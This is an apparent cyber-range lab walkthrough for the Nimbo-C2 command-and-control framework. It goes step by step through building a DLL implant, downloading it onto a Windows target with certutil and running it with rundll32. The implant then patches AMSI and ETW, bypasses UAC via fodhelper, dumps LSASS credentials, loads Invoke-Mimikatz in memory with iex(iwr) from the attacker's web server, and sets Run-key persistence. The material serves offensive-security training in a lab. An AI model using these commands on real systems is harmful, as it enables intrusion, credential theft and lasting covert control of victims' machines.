## **INTRODUCTION**

Nimbo-C2 is a simple and lightweight C2 framework written in Python with agents written in the Nim programming language, with some usage of .NET (by dynamically loading the CLR to the process). Nim is powerful, but interacting with Windows is much easier and more robust using Powershell, hence this combination is made.

Features of Nimbo-C2:

- Build EXE, DLL payloads.
    
- Packing payloads using UPX and obfuscate the PE section names (UPX0, UPX1) to make detection and unpacking harder.
    
- Encrypted HTTP communication (AES in CBC mode, key hardcoded in the agent and configurable by the config.jsonc).
    
- Auto-completion in the C2 Console for convenient interaction.
    
- In-memory Powershell commands execution.
    
- File download and upload commands.
    
- Built-in discovery commands.
    
- Screenshot taking, clipboard stealing, audio recording.
    
- Memory evasion techniques like NTDLL unhooking, ETW & AMSI patching.
    
- LSASS and SAM hives dumping.
    
- Shellcode injection.
    
- inline .NET assemblies execution.
    
- Persistence capabilities.
    
- UAC bypass methods.
    

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM and some tools located in the `/home/rangeadmin/Tools` folder.

Browser-based access is provided via the web service for GUI and ssh service for web shell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.55|rangeadmin|password_CR1|
|Windows|1921.68.125.75|rangeadmin|password_CR1|

For VPN access steps see the Rules section.

## **NIMBO-C2 USAGE**

### **SERVER**

In this scenario, we already have the Nimbo-C2 framework installed in the **/opt/Nimbo-C2/** directory of the Kali attack box. To start the server we need to be in the installation directory on the bash terminal and start the docker container hosting the C2 framework.

```
cd /opt/Nimbo-C2/Nimbo-C2
```

Before we start the server we can look at the **config.jsonc** file that is located in the current working directory.

```
ls -l
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/bc4b4ffa_02-cd-nimboc2-ls.png)

This file is used to configure various aspects of the C2 framework. We can use the **cat** tool to display the content of the file:

```
cat config.jsonc
```

The output is as shown below:

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/ea0edd4a_03-cat-config.png)

Some of the configurations include the listener profile, which can be configured to listen on a specific bind address and port. The default configuration is set to 0.0.0.0 which binds to all interfaces on the machine and uses port 80 for the client to connect to. Also, something of importance is the address field which by default is set to **localhost**. The default configuration looks like this:

```
"listener":
    {
        // currently only http protocol is supported
        "scheme": "http",
        // socket your listener will listen on
        "listen_on_address": "0.0.0.0",
        "listen_on_port": 80,
        // your actual c2 address
        "address": "localhost",
        "port": 80
    },
```

The next bit that we can configure is the agent. Here we can set up the sleep and jitter time frames for how often the agent checks in with the C2 server. Along with the time frame we can also configure the EXE and DLL payload by supplying a name to the files, the execution path for the EXE payload as well as the export name for the DLL payload. The default configuration looks like this:

```
    "agent":
    {
        // seconds to sleep after no-tasks call-home
        "call_home_timeframe": 1,
        // jitter in percent of call-home timeframe
        // for 10 seconds timeframe and 50% jitter - the agent will call home between 5 to 15 seconds
        "call_home_jitter_percent": 1,
        // seconds to sleep after initial execution
        "sleep_on_execution": 0,
        "exe":
        {
            // default exe filename - can be override (use build exe -h)
            "agent_filename": "na.exe",
            // path to be copied and executed from
            "execution_path": "C:\\\\ProgramData\\\\Prefetch\\\\na.exe"
        },
        "dll":
        {
            // default dll filename - can be override (use build dll -h)
            "agent_filename": "na.dll",
            // default dll export name - can be override (use build dll -h)
            // using this export name - nice to execute using regsvr32 <dll-path>
            "export_name": "DllRegisterServer"
        }
    },
```

The communication configuration is where the AES key and iv can be modified for the encryption of the HTTP communication. The default configuration looks like this:

```
    "communication":
    {
        // you'll probably want to change this
        // aes_key length = 32 chars
        "aes_key": "Nimbo-C2 w1ll r0ck y0ur w0rld :)",
        // aes_iv length = 16 chars
        "aes_iv": "----------------"
    },
```

Under the C2 configuration section, we can configure where the logs, agent data, and files extracted are stored. Here is where one can configure whether the listener is to start up on server start. The default configuration looks like this:

```
    "c2":
    {
        "logging":
        {
            // whether to log agent call homes data to a file
            "log_to_file": false,
            // log to this file
            "log_file": "Nimbo-C2.log"
        },
        "save_agents_data":
        {
            // whether to persist agent data between executions
            "save_on_exit": false,
            // log to this file
            "save_path": "agents_data.json"
        },
        // python-prompt-toolkit prompt colors
        "prompt":
        {
            "agent_prompt_color": "Crimson",
            "nimbo_prompt_color": "Aqua"
        },
        "general":
        {
            // whether to start the listener on Nimbo-C2.py execution
            "start_listener_on_start": true,
            // collect agents data to this folder
            "collect_folder": "collected"
        }
    },
```

The final bit of the configuration file focuses on the builder that creates the payload. The only configuration in this section is the UPX path that point to the UPX packer location that would be used when generating payloads that have been packed. The default configuration looks like this:

```
    "builder":
    {
        // define your local UPX binary path or define simple "upx" if installed and in path
        "upx_path": "upx"
    }
```

Before we start the docker instance modify the config.jsonc file by changing the address field to the IP of the Kali attack box, 192.168.125.55. It should now look something like this:

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/0eda42dd_04-cat-mod-config.png)

We can run the following command to start the docker instance:

```
sudo docker run -it --rm -p 80:80 -v $(pwd):/Nimbo-C2 -w /Nimbo-C2 itaymigdal/nimbo-dependencies
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/88eac79e_05-docker-run.png)

Next, we can launch the server

```
python3 Nimbo-C2.py
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/c73c0911_06-start-nimbo.png)

When the server starts the HTTP listener will get started automatically as that is the default configuration setting in the **config.jsonc** file for the server.

We can use the help command to interact with the server and see what options are available for us to use.

```
help
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/07876d2d_07-command-help.png)

### **LISTENERS**

The Nimbo-C2 framework comes with only the HTTP listener available. If we had modified the configuration to false for the listener at startup option we could use the listener start command to start a new listener. Considering we used the default configuration, the listener should be up and running and we can use the following command to verify this:

```
listener status
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/e83e0f58_08-listener-status.png)

We can proceed to create payloads using the available listeners.

### **PAYLOAD**

With the HTTP listener up and running with the necessary profile configurations, we can generate a payload to execute on our target Windows 10 machine. Nimbo-C2 allows us to create two types of payloads, EXE and DLL payloads, and pack them using the UPX packer. For this scenario, we will be focusing on the DLL payloads. To check how to create a DLL payload we can issue the following command:

```
build dll -h
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/39450a83_09-build-help.png)

Let's build a DLL payload using the following command:

```
build dll -x -o implant.dll
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/d75a4d52_10-build-dll.png)

This will create a payload called implant.dll that will be stored in the /opt/Nimbo-C2/Nimbo-C2 directory.

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/0152267d_11-implant-dll.png)

In an actual engagement, we would rely on techniques such as phishing or use an exploit to deliver the payload to the target, but for this scenario, we will just perform a simple transfer by downloading the payload directly. To make things easier and cleaner, copy the implant.dll file to the /home/rangeadmin/Tools folder so that when we start the HTTP server it will host all the necessary files we will need to access.

```
cp /opt/Nimbo-C2/Nimbo-C2/implant.dll ~/Tools/
```

```
ls -l
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/c010faae_12-tools.png)

Start an HTTP server from the /home/rangeadmin/Tools directory using the following command:

```
cd ~/Tools
```

```
python3 -m http.server
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/dc5dd2ab_13-python-http-server.png)

With the executable ready and hosted on the server, we can switch to the Windows 10 target box and start a command prompt. Click on the Start icon, then type "cmd" and click on the Command Prompt application.

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/9e0b693c_14-open-cmd.png)

We will use the **certutil** application that comes in built-in Windows 10 to download the payload to the Desktop of the currently logged-on user, which in this case will be the admin user.

Run the following commands to perform the transfer:

```
cd .\Desktop
```

```
certutil.exe -urlcache -split -f http://192.168.125.55:8000/implant.dll implant.dll
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/40b57069_urlcachesuccess.png)

With the executable successfully transferred to the Windows 10 box, we can now execute it to get a connection back on the Nimbo-C2 server. From the same command prompt we can use the rundll32 tool that comes in Windows to execute the DLL where we need to specify the export function which as per the default configuration is **DllRegisterServer**:

```
rundll32.exe implant.dll,DllRegisterServer
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/53188556_rundll32exerunning.png)

> Note: It may take a minute or two before a connection is received back on the Nimbo-C2 server.

We switch back to the attack box and we should see a new agent has checked in on the Nimbo-C2 dashboard after some time.

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/c08bf426_listenerconnected.png)

### **AGENTS**

We can list out all the agents that have connected back using the **agent list** command:

```
agent list
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/74f68497_agentlistsuccessful.png)

> Note: Each time an agent checks from a target it will contain a unique Agent ID which is what we use to interact with it.

To interact with the agent and perform post-exploitation activities. To interact with the agent, issue the following command:

```
agent interact <agent-id>
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/f59fdf3c_agentinteract.png)

To get a list of commands and modules we can run through the agent we can use the **help** command.

```
help
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/e6a90fa7_nimboc2help.png)

Let's dive into some of the inbuilt commands that come with the framework that can assist with evasion tactics. The first module is the unhook command that unhooks ntdll.dll library from the current running process the agent is calling back on.

```
unhook 
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/e9382006_unhook.png)

The next evasion module is the amsi command that patches Anti Malware Scan Interface (AMSI) out of the current process.

```
amsi
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/b7eed97c_amsi.png)

Lastly, under the evasion modules, we have the etw command that patches Event Tracing for Windows (ETW) out of the current process.

```
etw
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/ecf679de_etw.png)

Nimbo-C2 comes with some enumeration modules. One of them called **checksec**, checks for the security products that are installed on the victim endpoint.

```
checksec
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/b6ef23b0_checksec.png)

Another discovery module is the **software** command that checks for installed software (s) on the endpoint.

```
software
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/f88c81e7_software.png)

The pstree module enumerates all the running processes on the endpoint.

```
pstree
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/55392a1e_pstree.png)

We can use the **cmd** module to execute commands on the endpoint. Let us enumerate the host machine to see some information about the target.

```
cmd "systeminfo"
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/13605675_systeminfocommand.png)

Still using the **cmd** command we can check for the users that are configured on the host:

```
cmd "net users"
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/ff12f273_netuserscmd.png)

The **assembly** module executes .NET assemblies directly in memory. We can use it to execute Seatbelt to enumerate the target further. First, we need to copy the Seatbelt binary to the /opt/Nimbo-C2/Nimbo-C2 directory from a fresh terminal instance.

```
sudo cp ~/Tools/Seatbelt.exe /opt/Nimbo-C2/Nimbo-C2
```

```
ls -l /opt/Nimbo-C2/Nimbo-C2
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/3e838f8e_29-seatlbelt-copy.png)

Let us now execute it using the assembly command:

```
assembly Seatbelt.exe "-group=all"
```

> Note: It may take some time to run the above enumeration as this runs all the checks possible from within Seatbelt.

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/76de58f0_seatbeltassembly.png)

Another inbuilt module we can use for enumeration is the **screenshot** module, which takes a screenshot of the victims' screen and saves it to the C2 server.

```
screenshot
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/c1ee4158_screenshot.png)

We can open the screenshot image saved to disk using the following command on a new bash terminal:

```
open /opt/Nimbo-C2/Nimbo-C2/collected/<agent-id>/screenshot_<date>_<time>.png
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/efa57abf_screenshotshotted.png)

Using the show command we can check on the agent details:

```
show
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/6369e7e2_iselevatedfalse.png)

We can see that we are running in the **rundll32.exe** process as user **PC01\admin** who is an administrator but the current process is not running in an elevated state. To overcome this we can use the inbuilt **uac** module. For this scenario, we will use the **fodhelper** bypass technique to elevate to a high-privilege session.

```
uac fodhelper "regsvr32.exe c:\users\rangeadmin\desktop\implant.dll" die
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/878c9abb_fodhelpercommand.png)

> Note: Give it a few moments to complete execution and the agent to call back to the server.

We can run the show command when we get a confirmation of the agent calling back.

```
show
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/6267b02c_iselevatedtrue.png)

We can see that the agent is now running in the regsvr32.exe process and is elevated.

Now that we have an agent running in an elevated state, we can dump the lsass.exe process to get credentials that may be stored in memory. Let us use the **lsass** module using the **comsvcs** method.

```
lsass comsvcs
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/ea31c4b6_lsasscommand.png)

We can use the pypykatz tool on the Kali attack box to parse through the dump file to extract the credentials that are there. Run the following command in a fresh terminal:

```
pypykatz lsa minidump /opt/Nimbo-C2/Nimbo-C2/collected/<agent-id>/lsass.dmp
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/3bed4918_pypykatz.png)

We have successfully extracted the NT hash of the admin user. One caveat to note with this technique is that it will write the dmp file to disk of the victim before downloading it to the C2 server and then deleting the dmp file that was on the victim. If we want to try and be more stealthy we can execute a modified version of the **Invoke-Mimikatz** powershell script that is in the **Tools** folder. Since we already have an HTTP server running we can go ahead and execute the powershell script in memory by leveraging the inbuilt iex module.

```
iex iex(iwr -useb http://192.168.125.55:8000/Invoke-Mimikatz.ps1)
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/4e2d6848_mimikatzps1.png)

> Note: It is good OPSEC to have ran the evasion modules before executing commands in the new elevated session we got after running the User Access Control (UAC) bypass.

The final module we will use for this scenario is the **persist** module. This module creates a registry key that executes the command we supply to it where it tries to create it in the HKLM registry hive and if that doesn't work it will create it in the HKCU registry hive. We will use the run key method by issuing the following command:

```
persist run 'rundll32.exe c:\users\rangeadmin\desktop\implant.dll,DllRegisterServer' Nimbo-Persist
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/450a3f11_hklmpath.png)

Take note of the registry path, whether it is HKLM or HKCU, so that we can confirm it has been created on the target box. In my instance, it is created in the HKLM hive, as shown in the screenshot above.

Now, switch to the Windows 2016 server machine, and we can verify that the registry value has been created. From the **start** menu search for 'registry' and open the **Registry Editor**. If a UAC prompt pops up, click on Yes to allow the application to make changes to the device.

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/6e8e7aa2_open_registry.png)

Once the Registry Editor is open, it should look like the screenshot below:

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/86940c40_regedit01.png)

> Note: The HKEY_CURRENT_USER registry hive corelates to HKCU whereas HKEY_LOCAL_MACHINE registry corelates to HKLM.

Expand the appropriate registry hive to where our new registry was added as per the notification we received when we ran the **persist** command. In my case, it was created in 'HKCU\Software\Microsoft\Windows\CurrentVersion\Run'.

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/cf971e09_nimbopersist.png)

Now that we have confirmed that the registry is created, we can reboot it by issuing the following command in the command prompt:

```
shutdown /r /t 01
```

![](https://cdn.cyberranges.com/public/user/63930dbc915689001d1d42de/1a821ab5_41-reboot.png)

Back on the Kali attack box, run the show command to get the current session information:

```
show
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/2d150670_lastcheckin.png)

As the WIndows box reboots and we keep issuing the show command we note that there is no longer any communication from the agent. Switch back to the Windows 10 box and ensure you are able to access the Desktop environment. This will trigger the persistence command we had configured which will indicate the agent has connected.

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/45f1eee1_collected.png)

We can run the show command a few times and we should see that the **Last Check In** time is in sync with the current time meaning the agent is live.

```
show
```

![](https://cdn.cyberranges.com//public/user/63930dbc915689001d1d42de/7a173dfb_showelevatedfalse.png)

Also, note that the Process ID is different now after the reboot and we are back in a none elevated session.

### **CONCLUSION**

This brings us to the end of this scenario where we have gone through how to configure and use the Nimbo-C2 Framework for post-exploitation activity.